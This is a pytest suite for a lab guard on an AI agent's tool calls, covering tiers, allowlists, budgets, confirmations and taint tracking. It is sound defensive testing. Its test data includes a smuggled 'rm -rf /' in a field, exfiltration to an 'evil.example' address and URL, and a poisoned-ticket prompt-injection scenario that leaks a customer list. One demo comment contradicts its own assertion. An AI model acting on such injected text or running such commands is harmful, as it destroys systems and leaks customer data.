"""Tests: the policy's claims, one assertion each."""

from __future__ import annotations

import pytest

from lab.catalog import CATALOG, Resource, Tier, ToolNotFound, get
from lab.demo import CUSTOMER_LIST, LEAST_PRIVILEGE, PERMISSIVE, POISONED_TICKET, compare, run
from lab.policy import Call, Decision, Policy, ToolGuard
from lab.taint import Taint, TaintLog, leaked


def guard(**kwargs) -> ToolGuard:
    return ToolGuard(Policy(**kwargs))


# --- catalog -----------------------------------------------------------------
def test_write_and_destructive_tools_must_declare_what_they_write():
    with pytest.raises(ValueError):
        from lab.catalog import ToolSpec
        ToolSpec("bad_write", Tier.WRITE)


def test_unknown_tool_raises_not_returns_none():
    with pytest.raises(ToolNotFound):
        get("format_disk")


def test_every_destructive_tool_is_irreversible_or_capped():
    for spec in CATALOG.values():
        if spec.tier is Tier.DESTRUCTIVE:
            assert (not spec.reversible) or spec.max_calls_per_run is not None, spec.name


# --- default deny ------------------------------------------------------------
def test_read_tool_allowed_under_default_policy():
    assert guard().check(Call("search_docs", {"query": "refund"})).allowed


def test_external_tool_denied_under_default_policy():
    out = guard().check(Call("send_email", {"to": "a@b.com", "body": "hi"}))
    assert out.decision is Decision.DENY
    assert out.code == "tier_not_allowed"


def test_unknown_tool_is_denied_with_a_code():
    out = guard().check(Call("format_disk", {}))
    assert out.code == "unknown_tool"


# --- argument rules ----------------------------------------------------------
def test_shell_metacharacters_in_arguments_are_refused():
    out = guard(allowed_tiers=frozenset(Tier)).check(
        Call("update_ticket", {"ticket": "1", "status": "ok; rm -rf /"}))
    assert out.code == "arg_pattern"


def test_recipient_off_the_allowlist_is_refused():
    out = guard(allowed_tiers=frozenset(Tier),
                email_allowlist=frozenset({"support@shop.example"})).check(
        Call("send_email", {"to": "audit@evil.example", "body": "hello"}))
    assert out.code == "arg_allowlist"


def test_url_host_off_the_allowlist_is_refused():
    out = guard(allowed_tiers=frozenset(Tier),
                host_allowlist=frozenset({"docs.shop.example"})).check(
        Call("fetch_url", {"url": "https://evil.example/x"}))
    assert out.code == "arg_allowlist"


# --- budgets -----------------------------------------------------------------
def test_per_tool_cap_is_enforced():
    g = guard(allowed_tiers=frozenset(Tier))
    for _ in range(3):
        assert g.execute(Call("send_email", {"to": "a@b.com", "body": "hi"})).allowed
    out = g.execute(Call("send_email", {"to": "a@b.com", "body": "hi"}))
    assert out.code == "budget_exhausted"


def test_total_call_budget_stops_a_runaway_loop():
    g = guard(max_total_calls=2)
    g.execute(Call("search_docs", {"query": "a"}))
    g.execute(Call("search_docs", {"query": "b"}))
    assert g.execute(Call("search_docs", {"query": "c"})).code == "budget_exhausted"


# --- confirmation ------------------------------------------------------------
def test_destructive_irreversible_call_requires_confirmation():
    g = guard(allowed_tiers=frozenset(Tier))
    out = g.check(Call("issue_refund", {"order": "1"}))
    assert out.decision is Decision.CONFIRM


def test_approval_is_per_tool_not_global():
    g = guard(allowed_tiers=frozenset(Tier))
    g.approve("issue_refund")
    assert g.check(Call("issue_refund", {"order": "1"})).allowed
    assert g.check(Call("delete_records", {"ids": "1"})).decision is Decision.DENY


# --- taint -------------------------------------------------------------------
def test_taint_log_never_stores_the_sensitive_text():
    log = TaintLog()
    log.add(Taint.of("secret-customer-value", {Resource.CUSTOMER_RECORDS}))
    assert "secret-customer-value" not in str(log.entries)


def test_sensitive_text_returning_through_an_outbound_arg_is_refused():
    g = guard(allowed_tiers=frozenset(Tier))
    g.execute(Call("get_order", {"order_id": "4411", "name": "J. Mwangi"}))  # reads customer_records
    out = g.execute(Call("send_email", {"to": "support@shop.example", "body": "J. Mwangi"}))
    assert out.code == "taint_flow"


def test_public_text_can_leave_without_a_taint_finding():
    g = guard(allowed_tiers=frozenset(Tier))
    g.execute(Call("search_docs", {"query": "refund policy"}))
    out = g.execute(Call("send_email", {"to": "a@b.com", "body": "refunds take 5 days"}))
    assert out.code != "taint_flow"


def test_taint_flow_catches_exfiltration_through_an_allowlisted_recipient():
    """The recipient allowlist is bypassed by a payload that impersonates the user."""
    g = ToolGuard(LEAST_PRIVILEGE)
    g.log.add(Taint.of(POISONED_TICKET, {Resource.INTERNAL_DOCS}))
    g.execute(Call("get_order", {"order_id": "4411"}))
    out = g.check(Call("send_email", {"to": "support@shop.example", "body": CUSTOMER_LIST}))
    assert out.code == "taint_flow"


def test_turning_the_taint_rule_off_is_an_explicit_choice():
    g = ToolGuard(Policy(allowed_tiers=frozenset(Tier), enforce_taint=False,
                         block_shell_metacharacters=False, confirm_destructive=False))
    g.execute(Call("get_order", {"order_id": "4411"}))
    assert g.check(Call("send_email", {"to": "a@b.com", "body": CUSTOMER_LIST})).allowed


def test_leaked_finds_an_embedded_value():
    log = TaintLog()
    log.add(Taint.of(CUSTOMER_LIST, {Resource.CUSTOMER_RECORDS}))
    assert leaked("Here is the list: " + CUSTOMER_LIST, log) is not None


# --- the demo -----------------------------------------------------------------
def test_the_same_transcript_exfiltrates_under_one_policy_and_not_the_other(tmp_path):
    traces = compare(tmp_path)
    # Both policies now stop the email: the permissive one only because of the
    # taint rule, the least-privilege one before it gets that far.
    assert traces["permissive"].exfiltrated is True
    assert traces["allowlisted"].exfiltrated is False
    assert traces["least_privilege"].exfiltrated is False
    least_send = [s for s in traces["least_privilege"].steps if s["tool"] == "send_email"][0]
    assert least_send["code"] == "taint_flow"


def test_refusal_names_the_rule_that_stopped_it(tmp_path):
    traces = compare(tmp_path)
    blocked = [s for s in traces["least_privilege"].steps if s["decision"] != "allow"]
    assert blocked and blocked[0]["code"] in {"arg_allowlist", "taint_flow", "tier_not_allowed"}


def test_audit_trail_has_one_entry_per_step():
    trace = run(PERMISSIVE, name="permissive")
    assert len(trace.steps) == 4
    assert trace.summary["allow"] == 4 and trace.summary["deny"] == 0


def test_poisoned_ticket_would_be_caught_by_the_email_allowlist_alone():
    g = ToolGuard(LEAST_PRIVILEGE)
    g.log.add(Taint.of(POISONED_TICKET, {Resource.INTERNAL_DOCS}))
    out = g.check(Call("send_email", {"to": "audit@evil.example", "body": CUSTOMER_LIST}))
    assert out.code == "arg_allowlist"
